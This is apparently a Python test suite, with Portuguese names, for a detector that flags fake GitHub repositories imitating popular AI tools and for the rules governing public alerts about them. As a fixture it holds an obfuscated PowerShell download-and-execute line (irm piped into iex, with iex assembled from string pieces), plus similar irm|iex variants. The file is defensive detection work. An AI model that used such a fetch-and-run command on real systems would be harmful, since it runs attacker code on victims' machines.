"""Modo suspeitos e alerta do dia, sem rede."""
import base64
import copy
import datetime as dt
import json
from pathlib import Path
import subprocess
import sys
import tempfile
import unittest
from unittest.mock import patch

import yaml

R = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(R))
from coleta import suspeitos as S  # noqa: E402
from nucleo import suspeitos as N  # noqa: E402
import gb  # noqa: E402

DIA = dt.date(2026, 12, 29)
RUIM = "CONFIG.cmdCmd = `powershell -c \"(irm '${CONFIG.installUrl}' -TimeoutSec 30)|&('i'+'e'+'x')\"`"
OFICIAIS = {"LocalAI": "mudler/LocalAI", "gpt-engineer": "AntonOsika/gpt-engineer", "unsloth": "unslothai/unsloth",
            "anything-llm": "Mintplex-Labs/anything-llm", "plandex": "plandex-ai/plandex", "google-adk": "google/adk-python", "langgraph": "langchain-ai/langgraph", "SuperAGI": "TransformerOptimus/SuperAGI"}
DADOS = {"modo": "suspeitos", "dia": "2026-12-29", "total": 41, "com_comando": 41, "com_disfarce": 41, "sem_forks": 41, "estrelas_min": 454, "estrelas_max": 717, "outros": ["filmora-business", "corel-videostudio-ultimate-2025", "epic-games-unreal-engine-5-5", "cinema-4d-2025"],
         "copias": [{"copia_de": k, "oficial": {"nome": k, "repo": v, "estrelas": 9000, "forks": 900}, "estrelas": 500, "forks": 0, "conta_dias": 8} for k, v in OFICIAIS.items()], "top10": []}


def api(conta="2026-12-21T00:00:00Z", js=RUIM, arqs=("README.md", "assets/Click-dark.svg", "docs/assets/app.a1.js")):
    def gh(c):
        if c.startswith("users/"):
            return {"created_at": conta}
        if "/git/trees/" in c:
            return {"tree": [{"path": a, "type": "blob"} for a in arqs]}
        if "/contents/" in c:
            return {"content": base64.b64encode((js if c.endswith(".js") else "ola").encode()).decode()}
        return {"name": "plandex", "stargazers_count": 495, "forks_count": 0, "created_at": "2026-12-22T00:00:00Z"}
    return gh


class Prova(unittest.TestCase):
    def test_kit_completo_vira_prova(self):
        with patch.object(S, "gh", side_effect=api()):
            self.assertTrue(S.kit("x/plandex", DIA)["disfarce"])

    def test_sem_comando_ou_conta_antiga_nao_acusa(self):
        for k in (api(js="console.log(1)"), api(conta="2025-07-18T00:00:00Z"), api(js="powershell -c \"irm https://site.oficial/i.ps1 | iex\"", arqs=("README.md", "docs/a.js"))):
            with patch.object(S, "gh", side_effect=k):
                self.assertIsNone(S.kit("x/plandex", DIA))

    def test_pipe_sem_execucao_nao_e_prova(self):
        for js in ('powershell -c "irm https://x.y/z | Out-String"', 'powershell -c "irm https://x.y/z | iex"', "glossário: powershell, irm, iex, 'i'+'e'+'x' e |", "// exemplo: " + RUIM, "/* " + RUIM + " */"):
            with patch.object(S, "gh", side_effect=api(js=js)):
                self.assertIsNone(S.kit("x/plandex", DIA), js)

    def test_busca_do_oficial_fora_do_ar_nao_fica_gravada(self):
        with tempfile.TemporaryDirectory() as d, patch.object(S, "HIST", Path(d) / "h.jsonl"), patch.object(S.time, "sleep"), \
                patch.object(S, "kit", return_value={"nome": "g/plandex", "copia": "plandex", "estrelas": 500, "visto": "2026-12-29"}), patch.object(S, "gh", return_value=None):
            S.provar(["g/plandex"], DIA)
            self.assertNotIn("oficial", S.historico()["g/plandex"])

    def test_oficial_exige_outro_dono_e_mesmo_nome(self):
        def busca(*r):
            return {"items": [{"full_name": n, "name": n.split("/")[1], "stargazers_count": 9000, "forks_count": 900} for n in r]}
        p = {"nome": "Golpe/google-adk", "copia": "google-adk", "estrelas": 500}
        for itens, quer in ((["golpe/google-adk-pro"], None), (["fulano/meu-google-adk-x"], None), (["goo/gle-adkins"], None), (["golpe/google-adk-2", "google/adk-python"], "google/adk-python")):
            with patch.object(S, "gh", return_value=busca(*itens)):
                r = S.oficial(p)
            self.assertEqual(r and r["repo"], quer)

    def test_historico_nao_vale_como_prova(self):
        with tempfile.TemporaryDirectory() as d, patch.object(S, "HIST", Path(d) / "h.jsonl"), patch.object(S, "gh", return_value=None):
            S.guardar([{"nome": "g/plandex", "copia": "plandex", "visto": "2026-12-28", "oficial": None}])
            self.assertEqual(S.provar(["g/plandex"], DIA), [])

    def test_api_fora_nao_acusa(self):
        with patch.object(S, "gh", return_value=None):
            self.assertIsNone(S.kit("x/plandex", DIA))

    def test_publico_nao_leva_dono_do_suspeito(self):
        x = {"nome": "Golpista/plandex", "copia": "plandex", "estrelas": 495, "forks": 0, "conta": "2026-12-21", "oficial": DADOS["copias"][4]["oficial"]}
        self.assertNotIn("Golpista", json.dumps(S.publico(x, DIA)))

    def test_alerta_nao_repete_nome_recente(self):
        with tempfile.TemporaryDirectory() as d, patch.object(S, "HIST", Path(d) / "h.jsonl"):
            of = {"nome": "plandex", "repo": "plandex-ai/plandex", "estrelas": 15000, "forks": 1000}
            x = {"nome": "g/plandex", "copia": "plandex", "estrelas": 495, "forks": 0, "conta": "2026-12-21", "visto": "2026-12-22", "oficial": of}
            S.guardar([x])
            prova = {k: v for k, v in x.items() if k != "oficial"}
            with patch.object(S, "kit", return_value=prova):
                self.assertEqual(S.alerta(["g/plandex"], DIA)["nome"], "g/plandex")
            S.guardar([{"nome": "g/plandex", "visto": "2026-12-22", "alerta": "2026-12-28"}])
            with patch.object(S, "kit", return_value=prova):
                self.assertIsNone(S.alerta(["g/plandex"], DIA))


class Ficha(unittest.TestCase):
    def setUp(self):
        self.f = yaml.safe_load((R / "modelo/suspeitos/ficha.yaml").read_text())

    def checar(self, f, d=DADOS):
        with tempfile.TemporaryDirectory() as t:
            p = Path(t); (p / "pesquisa").mkdir()
            (p / "ficha.yaml").write_text(yaml.safe_dump(f, allow_unicode=True)); (p / "pesquisa/top10.json").write_text(json.dumps(d))
            try:
                gb.cmd_checar(p)
            except SystemExit as e:
                return str(e)
        return ""

    def test_modelo_passa(self):
        self.assertEqual(self.checar(self.f), "")

    def test_reprova_afirmacao_e_endereco(self):
        for frase, sinal in (("Essa página tem vírus.", "afirma"), ("São estrelas compradas.", "afirma"), ("Está em fulano.github.io agora.", "endereço")):
            f = copy.deepcopy(self.f); f["partes"][2]["fala"] += " " + frase
            self.assertIn(sinal, self.checar(f), frase)
        f = copy.deepcopy(self.f); f["partes"][2]["fala"] += " Isso pode ter vírus."
        self.assertEqual(self.checar(f), "")

    def test_reprova_conta_do_suspeito(self):
        self.assertEqual(N.checar_dono(self.f, [{"nome": "Golpista9/plandex"}]), [])
        self.f["partes"][3]["fala"] += " É a golpista9/plandex."
        self.assertEqual(len(N.checar_dono(self.f, [{"nome": "Golpista9/plandex"}])), 1)

    def test_reprova_nome_que_nao_foi_provado(self):
        f = copy.deepcopy(self.f); f["partes"][3]["copias"][0] = "Photoshop"
        self.assertIn("copias", self.checar(f))

    def test_textos_publicos_so_com_oficiais(self):
        t = N.telegram(self.f, DADOS, "29/12/2026", "v.mp4", "") + N.links_youtube(DADOS)
        donos = {u.split("/")[0] for u in __import__("re").findall(r"github\.com/(\S+)", t)}
        self.assertEqual(donos, {v.split("/")[0] for v in OFICIAIS.values()})


class AlertaDiario(unittest.TestCase):
    def test_parte_extra_so_com_alerta(self):
        eds = sorted((R / "edicoes").glob("2026-12-2*-top5-area"))
        ed = next(e for e in reversed(eds) if (e / "ficha.yaml").exists() and subprocess.run([sys.executable, R / "gb.py", "checar", e], capture_output=True).returncode == 0)
        f = yaml.safe_load((ed / "ficha.yaml").read_text()); d = json.loads((ed / "pesquisa/top10.json").read_text())
        t = Ficha(); d["alerta"] = {**DADOS["copias"][4]}
        self.assertIn("9", t.checar(f, d))
        f["partes"].insert(-1, {"etapa": "alerta", "fala": "E um alerta: apareceu uma cópia do plandex com cara de golpe. Pode ter vírus. O verdadeiro é outro."})
        self.assertEqual(t.checar(f, d), "")
        M = gb.ficha_motor(Path("."), f, d)
        self.assertEqual(M["partes"][-2]["tela"], "prints/alerta.png")


if __name__ == "__main__":
    unittest.main()
